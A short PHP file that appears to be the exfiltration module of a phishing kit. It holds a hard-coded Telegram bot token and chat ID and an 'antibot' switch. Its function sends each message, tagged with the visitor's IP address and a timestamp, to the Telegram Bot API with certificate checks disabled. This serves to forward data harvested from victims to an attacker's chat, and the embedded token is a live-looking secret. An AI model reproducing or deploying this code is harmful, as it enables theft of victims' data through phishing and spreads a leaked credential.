<?php 

$token = "7671320498:AAEm7yULsnfL_4yvbdL13aFUP1L3DJXw29M";
$id = "5476384915";

// use antibot? yes|no
$antibot = "yes";



function call($msg){
    global $token;
    global $id;
    $info = "

/- MORE INFO -/
IP: ".$_SERVER['REMOTE_ADDR']."
TIME: ".date("m/d/Y h:i:sa");

    $c = curl_init('https://api.telegram.org/bot'.$token.'/sendMessage?chat_id='.$id.'&text='.urlencode($msg.$info));
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($c);
    curl_close($c);
    return $res;
}
 


?>